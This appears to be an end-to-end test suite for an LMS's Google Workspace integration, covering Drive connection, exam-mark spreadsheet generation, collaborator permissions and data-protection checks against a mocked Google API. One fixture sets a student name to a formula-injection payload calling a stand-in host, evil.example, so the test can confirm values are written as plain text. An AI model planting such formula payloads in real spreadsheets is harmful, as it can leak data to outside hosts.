/**
 * Google Workspace integration, stage 1 (connection, folders, spreadsheet generation, collaborators) on PostgreSQL with
 * the in-memory Google fake (src/google-workspace/testing/fake-google.ts). Dummy data only. What is proven here is the
 * LMS's behaviour against the modelled Google API; real Google is checked by scripts/google-workspace-live-check.ts.
 *
 *   Mathematics "Round 3" test, paper marking, questions 10 / 5 / 10:
 *     student.j  — marked 7, 0, 9.5 and approved  → 7 | 0 | 9.5, total 16.5;
 *     student.j2 — marked, not approved           → — | — | —, total —.
 */
import { randomUUID } from 'node:crypto';

import { GoogleClient } from '../src/google-workspace/google-client.js';
import { SheetWriterService } from '../src/google-workspace/sheet-writer.service.js';
import { FakeGoogle } from '../src/google-workspace/testing/fake-google.js';
import { bearer, createTestApp, login, PDF, type TestContext } from './helpers.js';

const minutes = (m: number) => new Date(Date.now() + m * 60_000).toISOString();
const GW = '/api/v1/admin/google-workspace';

describe('Google Workspace — connection, spreadsheets, collaborators (e2e, mocked Google)', () => {
  let ctx: TestContext;
  let fake: FakeGoogle;
  let writer: SheetWriterService;
  let sa: string, admin: string, student: string, cx: string;
  let maths: string, testId: string, draftId: string, coachId: string;
  let sheetId: string, spreadsheetId: string;
  const http = () => ctx.http();
  const p = () => ctx.prisma;
  const status = async (req: any) => { const r = await req; return [r.status, r.body?.code ?? null]; };
  const T = '/api/v1/admin/tests';
  const M = (id: string) => `${T}/${id}/marking`;

  const newTest = async (title: string, questions: number[], publish = true) => {
    const res = await http().post(T).set(bearer(admin)).send({
      title, subjectId: maths, division: 'ALL', answerFormat: 'BOTH', opensAt: minutes(-60), closesAt: minutes(120),
      maxMarks: questions.reduce((a, b) => a + b, 0), questions: questions.map((m, i) => ({ prompt: `Question ${i + 1}`, maxMarks: m })),
    }).expect(201);
    const id = res.body.id as string;
    await http().put(`${T}/${id}/files/marking-guide`).set(bearer(admin)).attach('file', PDF, 'guide.pdf').expect(200);
    if (publish) await http().post(`${T}/${id}/publish`).set(bearer(admin)).expect(200);
    return id;
  };

  beforeAll(async () => {
    process.env.GOOGLE_WORKSPACE_ENABLED = 'true';
    delete process.env.GOOGLE_SERVICE_ACCOUNT_KEY_BASE64;
    ctx = await createTestApp();
    writer = ctx.app.get(SheetWriterService);
    maths = (await p().discipline.findUniqueOrThrow({ where: { code: 'MATHEMATICS' } })).id;
    const hash = (await p().user.findUniqueOrThrow({ where: { id: ctx.ids.admin } })).passwordHash;
    await p().user.create({ data: { username: 'gw.sa', firstName: 'Super', lastName: 'Admin', email: 'gw.sa@test.local', role: 'SUPER_ADMIN', passwordHash: hash, activatedAt: new Date() } });
    coachId = (await p().user.create({ data: { username: 'gw.coach', firstName: 'Gw', lastName: 'Coach', email: 'gw.coach@test.local', role: 'MENTOR', passwordHash: hash, activatedAt: new Date() } })).id;
    sa = await login(ctx, 'gw.sa');
    admin = await login(ctx, 'admin');
    student = await login(ctx, 'student.j');
    cx = await login(ctx, 'gw.coach');
    const sj2 = await login(ctx, 'student.j2');
    await http().post('/api/v1/admin/test-markers').set(bearer(admin)).send({ coachId, subjectId: maths }).expect(201);

    testId = await newTest('Mathematics Olympiad Round 3', [10, 5, 10]);
    draftId = await newTest('Draft test', [4], false);
    for (const tok of [student, sj2]) await http().post(`/api/v1/me/tests/${testId}/submission`).set(bearer(tok)).send({ clientKey: randomUUID(), typedAnswer: 'answers' }).expect(201);
    await p().$executeRaw`UPDATE "Test" SET "closesAt" = (clock_timestamp() AT TIME ZONE 'UTC') - interval '1 second', "opensAt" = (clock_timestamp() AT TIME ZONE 'UTC') - interval '2 hours' WHERE "id" = ${testId}`;
    await http().post(`${M(testId)}/distribute`).set(bearer(admin)).send({ coachIds: [coachId] }).expect(200);
    const qs = (await p().testQuestion.findMany({ where: { testId }, orderBy: { order: 'asc' } })).map((q) => q.id);
    for (const [sid, marks] of [[ctx.ids.studentJunior, [7, 0, 9.5]], [ctx.ids.studentJunior2, [3, 3, 3]]] as const) {
      const sub = await p().testSubmission.findUniqueOrThrow({ where: { testId_studentId: { testId, studentId: sid } } });
      await http().post(`/api/v1/marking/submissions/${sub.publicCode}/marking/submit`).set(bearer(cx)).send({ scores: qs.map((questionId, i) => ({ questionId, marks: marks[i] })) }).expect(200);
    }
    const subJ = await p().testSubmission.findUniqueOrThrow({ where: { testId_studentId: { testId, studentId: ctx.ids.studentJunior } } });
    await http().post(`${M(testId)}/submissions/${subJ.id}/approve`).set(bearer(admin)).send({}).expect(200);
    // A name that would be a formula if it were ever evaluated.
    await p().user.update({ where: { id: ctx.ids.studentJunior2 }, data: { firstName: '=IMPORTXML("http://evil.example","//a")', lastName: 'Two', gender: 'FEMALE' } });
  }, 180_000);

  afterAll(async () => {
    delete process.env.GOOGLE_WORKSPACE_ENABLED;
    ctx?.app.get(GoogleClient).useForTests(null);
    await ctx?.app.close();
  });

  it('off unless GOOGLE_WORKSPACE_ENABLED; Super Administrators only; 503 while no service account key is configured', async () => {
    process.env.GOOGLE_WORKSPACE_ENABLED = 'false';
    expect(await status(http().get(GW).set(bearer(sa)))).toEqual([404, 'FEATURE_DISABLED']);
    process.env.GOOGLE_WORKSPACE_ENABLED = 'true';
    expect((await http().get(GW).set(bearer(admin))).status).toBe(403);
    expect((await http().get(GW).set(bearer(student))).status).toBe(403);
    expect((await http().get(GW)).status).toBe(401);
    const o = (await http().get(GW).set(bearer(sa)).expect(200)).body;
    expect(o).toMatchObject({ enabled: true, credentialsConfigured: false, realDataApproved: true, connection: null });
    expect(await status(http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: 'drive-test' }))).toEqual([503, 'GOOGLE_NOT_CONFIGURED']);
    const caps = (await http().get('/api/v1').expect(200)).body.capabilities.features;
    expect(caps).toContain('googleWorkspace');
  });

  it('connects the Shared Drive the service account can open; creates the root folder once', async () => {
    fake = new FakeGoogle();
    fake.addSharedDrive('drive-test', 'ROF Test Drive');
    ctx.app.get(GoogleClient).useForTests(fake);
    expect(await status(http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: 'drive-missing' }))).toEqual([400, 'SHARED_DRIVE_NOT_ACCESSIBLE']);
    const o = (await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: 'drive-test' }).expect(200)).body;
    expect(o.connection).toMatchObject({ status: 'CONNECTED', sharedDriveName: 'ROF Test Drive', rootFolderName: 'ROF LMS', folderTemplate: '{year} Olympiad/{programme}/{round}', papersFolderName: 'Student Papers' });
    await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: 'drive-test' }).expect(200);
    expect(fake.filesIn('drive-test').filter((f) => f.name === 'ROF LMS')).toHaveLength(1);
    const audit = await p().auditLog.count({ where: { action: 'GOOGLE_WORKSPACE_CONNECTED' } });
    expect(audit).toBe(2);
  });

  it('only published examinations with questions; one spreadsheet per examination, year and round', async () => {
    const tests = (await http().get(`${GW}/tests?programmeId=${maths}`).set(bearer(sa)).expect(200)).body;
    expect(tests.map((t: any) => t.id)).toContain(testId);
    expect(tests.map((t: any) => t.id)).not.toContain(draftId);
    expect(tests.find((t: any) => t.id === testId)).toMatchObject({ questions: 3, submissions: 2 });
    expect(await status(http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId: draftId, year: 2026, roundLabel: 'Round 1' }))).toEqual([409, 'TEST_NOT_PUBLISHED']);
    expect(await status(http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 1999, roundLabel: 'Round 3' }))).toEqual([400, 'VALIDATION_FAILED']);
  });

  it('generates the spreadsheet from the LMS: dynamic question columns, approved marks only, the official total, values written RAW', async () => {
    const modes: Array<{ range: string; mode: string }> = [];
    const orig = fake.updateValues.bind(fake);
    fake.updateValues = async (id, range, values, mode = 'RAW') => { modes.push({ range, mode }); return orig(id, range, values, mode); };
    const created = (await http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2026, roundLabel: 'Round 3' }).expect(202)).body;
    expect(created.status).toBe('GENERATING');
    sheetId = created.id;
    await writer.idle();
    fake.updateValues = orig;
    const sheet = (await http().get(`${GW}/sheets/${sheetId}`).set(bearer(sa)).expect(200)).body;
    expect(sheet).toMatchObject({ status: 'ACTIVE', year: 2026, round: 'Round 3', questions: 3, rows: 2, title: 'Mathematics Round 3 2026 - Student Records', lastError: null });
    spreadsheetId = sheet.spreadsheetId;
    expect(sheet.spreadsheetUrl).toContain(spreadsheetId);

    const grid = fake.grid(spreadsheetId);
    const header = grid[0] as string[];
    expect(header.filter((h) => /^Q\d/.test(h))).toEqual(['Q1 (max 10)', 'Q2 (max 5)', 'Q3 (max 10)']);
    expect(header.slice(0, 3)).toEqual(['Row ID (do not edit)', 'Student ID', 'Student name']);
    const col = (h: string) => header.indexOf(h);
    const rowOf = (studentId: string) => grid.find((r) => r[col('Student ID')] === studentId)!;
    const j = rowOf(ctx.ids.studentJunior), j2 = rowOf(ctx.ids.studentJunior2);
    expect([j[col('Q1 (max 10)')], j[col('Q2 (max 5)')], j[col('Q3 (max 10)')], j[col('Total marks')], j[col('Maximum marks')]]).toEqual([7, 0, 9.5, 16.5, 25]);
    expect([j2[col('Q1 (max 10)')], j2[col('Total marks')]]).toEqual(['—', '—']);
    expect([j[col('Programme')], j[col('Examination')], j[col('Examination round')], j[col('Camp status')], j[col('Level')]]).toEqual(['Mathematics', 'Mathematics Olympiad Round 3', 'Round 3', 'Not assessed', 'S2']);
    expect(j2[col('Gender')]).toBe('Female');
    // The row id is the submission id and every data row carries it as developer metadata (survives sorting).
    const subJ = await p().testSubmission.findUniqueOrThrow({ where: { testId_studentId: { testId, studentId: ctx.ids.studentJunior } } });
    expect(j[0]).toBe(subJ.id);
    expect(fake.rowOf(spreadsheetId, subJ.id)).toBe(grid.indexOf(j));
    expect(fake.tab(spreadsheetId).hiddenColumns.has(0)).toBe(true);
    expect(fake.tab(spreadsheetId).title).toBe('Students');
    // A formula-looking name is stored as text: every data write is RAW; USER_ENTERED only for the paper-link column.
    expect(j2[col('Student name')]).toBe('=IMPORTXML("http://evil.example","//a") Two');
    const linkLetter = String.fromCharCode(65 + col('Paper link'));
    expect(modes.filter((m) => m.mode === 'USER_ENTERED').every((m) => m.range.includes(`!${linkLetter}`))).toBe(true);
    expect(modes.some((m) => m.mode === 'RAW' && m.range.endsWith('!A1'))).toBe(true);
    // Baselines for both rows.
    expect(await p().googleSheetRow.count({ where: { sheetId } })).toBe(2);
    // Folders: ROF LMS / 2026 Olympiad / Mathematics / Round 3 / Student Papers, and the file found by its appProperties.
    const names = [...fake.files.values()].filter((f) => f.mimeType.endsWith('folder')).map((f) => f.name);
    for (const n of ['2026 Olympiad', 'Mathematics', 'Round 3', 'Student Papers']) expect(names.filter((x) => x === n)).toHaveLength(1);
    expect((await fake.findFileByAppProperty('drive-test', 'rofSheetId', sheetId))?.id).toBe(spreadsheetId);
    // Protected: the header and every protected column for the service account only.
    const ranges = fake.protectedRangesOf(spreadsheetId);
    expect(ranges.length).toBeGreaterThan(1);
    expect(ranges.every((r) => r.editors.includes(fake.serviceAccountEmail()))).toBe(true);
    expect(await p().auditLog.count({ where: { action: 'GOOGLE_SHEET_GENERATED', entityId: sheetId } })).toBe(1);
  });

  it('refuses a second spreadsheet for the same examination, year and round; another round reuses the year and programme folders', async () => {
    expect(await status(http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2026, roundLabel: 'Round 3' }))).toEqual([409, 'SHEET_EXISTS']);
    const other = (await http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2026, roundLabel: 'Round 4' }).expect(202)).body;
    await writer.idle();
    expect((await http().get(`${GW}/sheets/${other.id}`).set(bearer(sa)).expect(200)).body.status).toBe('ACTIVE');
    const folders = [...fake.files.values()].filter((f) => f.mimeType.endsWith('folder'));
    expect(folders.filter((f) => f.name === 'Mathematics')).toHaveLength(1);
    expect(folders.filter((f) => f.name === 'Student Papers')).toHaveLength(2);
    expect((await http().get(`${GW}/sheets`).set(bearer(sa)).expect(200)).body).toHaveLength(2);
  });

  it('a Google failure marks the spreadsheet FAILED with the reason; regenerating resumes with the same file (no duplicate)', async () => {
    const s = (await http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2026, roundLabel: 'Round 5' }).expect(202)).body;
    fake.failNext('updateValues', 400, 1);
    await writer.idle();
    const failed = (await http().get(`${GW}/sheets/${s.id}`).set(bearer(sa)).expect(200)).body;
    expect(failed.status).toBe('FAILED');
    expect(failed.lastError).toContain('Injected 400');
    await http().post(`${GW}/sheets/${s.id}/regenerate`).set(bearer(sa)).expect(202);
    await writer.idle();
    expect((await http().get(`${GW}/sheets/${s.id}`).set(bearer(sa)).expect(200)).body.status).toBe('ACTIVE');
    expect([...fake.files.values()].filter((f) => f.appProperties?.rofSheetId === s.id)).toHaveLength(1);
  });

  it('collaborators: restricted sharing of the spreadsheet and Viewer on its papers folder; editors get their column groups only', async () => {
    const C = `${GW}/sheets/${sheetId}/collaborators`;
    const sheet = await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } });
    expect(await status(http().post(C).set(bearer(sa)).send({ email: 'x@example.org', role: 'EDITOR', groups: ['EVERYTHING'] }))).toEqual([400, 'VALIDATION_FAILED']);
    const camp = (await http().post(C).set(bearer(sa)).send({ email: 'Camp.Team@Example.org', role: 'EDITOR', groups: ['CAMP', 'REMARKS'] }).expect(201)).body;
    expect(camp).toMatchObject({ email: 'camp.team@example.org', role: 'EDITOR', groups: ['CAMP', 'REMARKS'], status: 'ACTIVE' });
    await http().post(C).set(bearer(sa)).send({ email: 'viewer@example.org', role: 'VIEWER', groups: ['MARKS'] }).expect(201);
    expect(await status(http().post(C).set(bearer(sa)).send({ email: 'viewer@example.org', role: 'VIEWER' }))).toEqual([409, 'COLLABORATOR_EXISTS']);
    expect(fake.permissionsOf(spreadsheetId).map((x) => [x.email, x.role]).sort()).toEqual([['camp.team@example.org', 'writer'], ['viewer@example.org', 'reader']]);
    expect(fake.permissionsOf(sheet.papersFolderId!).map((x) => [x.email, x.role]).sort()).toEqual([['camp.team@example.org', 'reader'], ['viewer@example.org', 'reader']]);
    // Viewers never edit columns; the camp team edits camp and remarks, never identity or marks.
    const list = (await http().get(C).set(bearer(sa)).expect(200)).body;
    expect(list.find((c: any) => c.email === 'viewer@example.org').groups).toEqual([]);
    const layout = sheet.layout as Array<{ key: string }>;
    const editorsAt = (key: string) => {
      const i = layout.findIndex((c) => c.key === key);
      return fake.protectedRangesOf(spreadsheetId).find((r) => r.range.startRowIndex === 1 && r.range.startColumnIndex <= i && i < r.range.endColumnIndex)!.editors;
    };
    expect(editorsAt('campStatus')).toContain('camp.team@example.org');
    expect(editorsAt('remarks')).toContain('camp.team@example.org');
    for (const k of ['studentName', 'q1', 'total', 'rowId', 'paperLink']) expect(editorsAt(k)).toEqual([fake.serviceAccountEmail()]);

    // Change: the camp team may also propose mark corrections.
    await http().patch(`${C}/${camp.id}`).set(bearer(sa)).send({ groups: ['CAMP', 'REMARKS', 'MARKS'] }).expect(200);
    expect(editorsAt('q2')).toContain('camp.team@example.org');
    // Columns switched off for the whole sheet are protected for everyone.
    await http().put(`${GW}/sheets/${sheetId}/columns`).set(bearer(sa)).send({ MARKS: false }).expect(200);
    expect(editorsAt('q2')).toEqual([fake.serviceAccountEmail()]);
    await http().put(`${GW}/sheets/${sheetId}/columns`).set(bearer(sa)).send({ MARKS: true }).expect(200);
    // Remove: both permissions are gone.
    const viewer = list.find((c: any) => c.email === 'viewer@example.org');
    await http().delete(`${C}/${viewer.id}`).set(bearer(sa)).expect(200);
    expect(fake.permissionsOf(spreadsheetId).map((x) => x.email)).toEqual(['camp.team@example.org']);
    expect(fake.permissionsOf(sheet.papersFolderId!).map((x) => x.email)).toEqual(['camp.team@example.org']);
    expect(await p().auditLog.count({ where: { action: { startsWith: 'GOOGLE_SHEET_COLLABORATOR' }, entityId: sheetId } })).toBe(4);
  });

  it('a production instance refuses real student data until the data-protection review is recorded', async () => {
    const before = process.env.NODE_ENV;
    process.env.NODE_ENV = 'production';
    try {
      expect(await status(http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2026, roundLabel: 'Round 9' }))).toEqual([403, 'DATA_PROTECTION_REVIEW_PENDING']);
      expect(await status(http().post(`${GW}/sheets/${sheetId}/collaborators`).set(bearer(sa)).send({ email: 'y@example.org', role: 'VIEWER' }))).toEqual([403, 'DATA_PROTECTION_REVIEW_PENDING']);
      expect((await http().get(GW).set(bearer(sa)).expect(200)).body.realDataApproved).toBe(false);
    } finally {
      process.env.NODE_ENV = before;
    }
  });

  it('pause and resume; disconnect stops everything without deleting Drive files (optionally revoking access); reconnect resumes', async () => {
    await http().patch(`${GW}/sheets/${sheetId}/status`).set(bearer(sa)).send({ status: 'PAUSED' }).expect(200);
    await http().patch(`${GW}/sheets/${sheetId}/status`).set(bearer(sa)).send({ status: 'ACTIVE' }).expect(200);
    const files = fake.files.size;
    const o = (await http().delete(`${GW}/connection?revokeAccess=true`).set(bearer(sa)).expect(200)).body;
    expect(o.connection.status).toBe('DISCONNECTED');
    expect(fake.files.size).toBe(files);
    expect(fake.permissionsOf(spreadsheetId)).toEqual([]);
    expect((await http().get(`${GW}/sheets/${sheetId}`).set(bearer(sa)).expect(200)).body.status).toBe('DISCONNECTED');
    expect(await status(http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2027, roundLabel: 'Round 1' }))).toEqual([409, 'GOOGLE_NOT_CONNECTED']);
    await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: 'drive-test' }).expect(200);
    expect((await http().get(`${GW}/sheets/${sheetId}`).set(bearer(sa)).expect(200)).body.status).toBe('ACTIVE');
  });

  it("another Shared Drive never reactivates (or keeps active) the spreadsheets of the previous one; their files and access records stay; the original Drive resumes them", async () => {
    fake.addSharedDrive("drive-other", "Another Drive");
    const sheetsOfFirst = (await p().googleSheet.findMany({ where: { spreadsheetId: { not: null } }, select: { id: true } })).map((x) => x.id);
    expect((await p().googleSheet.findMany({ where: { id: { in: sheetsOfFirst } } })).every((x) => x.status === "ACTIVE")).toBe(true);
    const files = fake.files.size;
    const permissions = fake.permissionsOf(spreadsheetId);
    const collaborators = await p().googleSheetCollaborator.findMany({ orderBy: { id: "asc" } });
    const statusOf = async () => (await p().googleSheet.findMany({ where: { id: { in: sheetsOfFirst } }, select: { status: true } })).map((x) => x.status);
    // Straight from one Drive to the other: the first Drive's spreadsheets stop.
    const o = (await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: "drive-other" }).expect(200)).body;
    expect(o.connection.sharedDriveName).toBe("Another Drive");
    expect(new Set(await statusOf())).toEqual(new Set(["DISCONNECTED"]));
    // Disconnect and connect the other Drive again: still nothing of the first Drive comes back.
    await http().delete(`${GW}/connection`).set(bearer(sa)).expect(200);
    await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: "drive-other" }).expect(200);
    expect(new Set(await statusOf())).toEqual(new Set(["DISCONNECTED"]));
    expect(await status(http().post(`${GW}/sheets/${sheetId}/collaborators`).set(bearer(sa)).send({ email: "z@example.org", role: "VIEWER" }))).toEqual([409, "SHEET_NOT_READY"]);
    // Nothing in the first Drive or in the access records was touched.
    expect(fake.files.size).toBe(files + 1);                                  // + the new Drive's root folder only
    expect(fake.permissionsOf(spreadsheetId)).toEqual(permissions);
    expect(await p().googleSheetCollaborator.findMany({ orderBy: { id: "asc" } })).toEqual(collaborators);
    const audit = await p().auditLog.findFirstOrThrow({ where: { action: "GOOGLE_WORKSPACE_CONNECTED" }, orderBy: { createdAt: "desc" } });
    expect(audit.metadata).toMatchObject({ sharedDriveId: "drive-other", previousSharedDriveId: "drive-other", spreadsheetsResumed: 0 });
    // Back to the original Drive: its spreadsheets resume.
    await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: "drive-test" }).expect(200);
    expect(new Set(await statusOf())).toEqual(new Set(["ACTIVE"]));
  });
});
